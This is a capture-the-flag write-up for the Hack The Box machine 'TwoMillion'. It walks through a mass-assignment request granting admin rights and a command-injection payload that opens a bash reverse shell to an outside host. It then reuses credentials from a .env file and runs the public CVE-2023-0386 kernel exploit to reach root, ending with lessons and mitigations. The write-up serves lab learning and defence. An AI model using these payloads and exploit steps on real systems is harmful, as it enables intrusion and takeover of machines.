# TwoMillion

| | |
|---|---|
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Difficulty** | Easy |
| **Release / Retired** | YYYY-MM-DD |
| **Date solved** | YYYY-MM-DD |
| **IP** | 10.129.198.51 |

## Summary

TwoMillion is an Easy-rated Linux machine centered around HTB's own "2 Million users" invite-code website. The box starts with reverse-engineering client-side JavaScript to recover a hidden API endpoint, decoding a ROT13-then-Base64-encrypted invite code to register an account, then abusing an undocumented `/api/v1/admin` API surface to escalate a normal account to admin via a mass-assignment vulnerability. From there, a command injection in the admin VPN-generation endpoint provides an initial shell as `www-data`. Credentials found in a `.env` file grant access to the `admin` user, and a kernel-level OverlayFS/FUSE vulnerability (CVE-2023-0386) is used to escalate to root.

**Attack chain:** JS source review → decode ROT13/Base64 hint → recover invite code → register account → discover hidden `/api/v1/admin` endpoints → mass-assignment to `is_admin:1` → command injection in `/api/v1/admin/vpn/generate` → shell as `www-data` → `.env` credentials → `su admin` → CVE-2023-0386 (OverlayFS/FUSE) → root.

## Tools used

- nmap
- Browser Dev Tools (Debugger / Network / Console)
- CyberChef (ROT13, Base64 decoding)
- Burp Suite (Repeater)
- ffuf
- netcat
- CVE-2023-0386 exploit (sxlmnwb/CVE-2023-0386)

## Enumeration

### Port scan

```
nmap -sC -sV -p- -T4 -oN nmapscans/twomillion_machine <IP>
```

Notable results:

| Port | Service | Version | Notes |
|------|---------|---------|-------|
| 22 | SSH | | |
| 80 | HTTP | nginx | Hostname `2million.htb`, required `/etc/hosts` entry |

### Service enumeration

Added the host to `/etc/hosts` to resolve the virtual host:

```
echo "10.129.198.51 2million.htb" | sudo tee -a /etc/hosts
```

With the site accessible, the `/invite` page stood out: it allowed account registration via a referral code. Dev Tools → Debugger revealed a `js` folder containing `inviteapi.min.js`. Inspecting it in the Network tab showed a `makeInviteCode()` function that POSTs to an endpoint for generating invite codes.

## Foothold

### Vulnerability

Invoking `makeInviteCode()` directly from the DevTools Console returned a ROT13-encrypted hint:

```
data: "Va beqre gb trarengr gur vaivgr pbqr, znxr n CBFG erdhrfg gb /ncv/i1/vaivgr/trarengr"
enctype: "ROT13"
```

Decoded via CyberChef (ROT13):

```
In order to generate the invite code, make a POST request to /api/v1/invite/generate
```

A direct browser GET to that endpoint returned `405 Not Allowed`, but a POST succeeded:

```
curl -X POST http://2million.htb/api/v1/invite/generate
```

Response:

```json
{"0":200,"success":1,"data":{"code":"VFAwUVctUFNIVzItV09TWTQtWEZUVEo=","format":"encoded"}}
```

Base64-decoding `data.code` in CyberChef gave the usable referral code: `750PS-W5AQB-WK0NO-53QFL`.

### Exploitation

Registered an account using the recovered referral code, gaining access to the dashboard. Manual enumeration of **Access → Connection Pack** revealed a VPN-file generator at `/api/v1/user/vpn/generate`.

Suspecting a parallel `/api/v1/admin` surface, an `ffuf` fuzzing attempt against `/api/v1/admin/FUZZ` produced no results. Instead, Burp Suite Repeater was used: a normal GET to `/api/v1/user/vpn/generate` was forwarded to Repeater and the request line changed to `GET /api/v1/admin`. The response enumerated three hidden admin endpoints:

```
"admin":{
  "GET":{"/api/v1/admin/auth":"Check if user is admin"},
  "POST":{"/api/v1/admin/vpn/generate":"Generate VPN for specific user"},
  "PUT":{"/api/v1/admin/settings/update":"Update user settings"}
}
```

`GET /api/v1/admin/auth` initially confirmed the account was not admin. A mass-assignment vulnerability in `/api/v1/admin/settings/update` allowed self-promotion to admin:

```
PUT /api/v1/admin/settings/update HTTP/1.1
Host: 2million.htb
Cookie: PHPSESSID=qsc1780s1pj15do4kvqdt624ak
Content-Type: application/json
Content-Length: 46

{
    "email":"test@test.com",
    "is_admin":1
}
```

A re-check of `/api/v1/admin/auth` now returned `true`. With admin access confirmed, `/api/v1/admin/vpn/generate` was found vulnerable to command injection via the `username` field. With a netcat listener running (`nc -l 4444`), the following request was sent via Burp Repeater:

```
POST /api/v1/admin/vpn/generate HTTP/1.1
Host: 2million.htb
Cookie: PHPSESSID=qsc1780s1pj15do4kvqdt624ak
Content-Type: application/json
Content-Length: 74

{
    "email":"test@test.com",
    "is_admin":1,
    "username":"test; bash -c 'bash -i >& /dev/tcp/10.10.14.7/4444 0>&1'; #"
}
```

This returned a reverse shell as `www-data`.

## Privilege escalation: user

Shell was upgraded with:

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Enumeration of `/var/www/html/.env` (PHP environment variable storage) revealed admin credentials: `admin` / `SuperDuperPass123`. Using `su - admin` with these credentials granted access to the `admin` user account and the first flag.

## Privilege escalation: root

Reviewing `/var/mail/admin` revealed an internal email referencing an urgent OS patch, hinting at a serious Linux kernel CVE affecting **OverlayFS / FUSE**:

> Subject: Urgent: Patch System OS — mentions a kernel CVE in OverlayFS/FUSE that needs patching before the system "gets popped."

This pointed to **CVE-2023-0386**, a privilege escalation vulnerability in the Linux kernel's OverlayFS implementation involving improper ownership handling when copying capabilities between mismatched user namespaces.

Exploitation steps:

1. `git clone https://github.com/sxlmnwb/CVE-2023-0386` — clone the exploit repo
2. `scp -r CVE-2023-0386 admin@2million.htb:/tmp/CVE-2023-0386` — transfer to target
3. On target: `make` — build/unzip the exploit
4. Shell 1: `./fuse ./ovlcap/lower ./gc`
5. Shell 2: `./exp`
6. Confirmed root with `whoami`

Root flag obtained.

## Lessons learned

- Client-side JavaScript can leak hidden API endpoints and "obfuscated" hints (ROT13/Base64 are not security controls).
- APIs should never trust client-supplied fields like `is_admin` for authorization decisions (mass assignment).
- Admin-only API surfaces must validate and sanitize all user-controlled input passed to shell commands — command injection in `username` was directly exploitable.
- Sensitive credentials should not be stored in world-readable `.env` files, and unique strong passwords should be used per account.
- Kernel patching cadence matters: CVE-2023-0386 was a known, published OverlayFS vulnerability at the time of compromise.

## Mitigations

- Remove or properly authenticate/authorize all hidden `/api/v1/admin/*` endpoints; never rely on obscurity.
- Enforce server-side allow-listing of updatable fields (reject client-supplied `is_admin` in settings updates).
- Sanitize and validate all input used in system/shell calls; avoid passing user input directly to command execution.
- Restrict `.env` file permissions and avoid committing/storing plaintext credentials where other services or users can read them.
- Apply kernel security patches promptly, especially for publicly disclosed CVEs like CVE-2023-0386.

## References

- [CVE-2023-0386 exploit (sxlmnwb)](https://github.com/sxlmnwb/CVE-2023-0386)
- [NVD - CVE-2023-0386](https://nvd.nist.gov/vuln/detail/CVE-2023-0386)

*Flags intentionally omitted.*
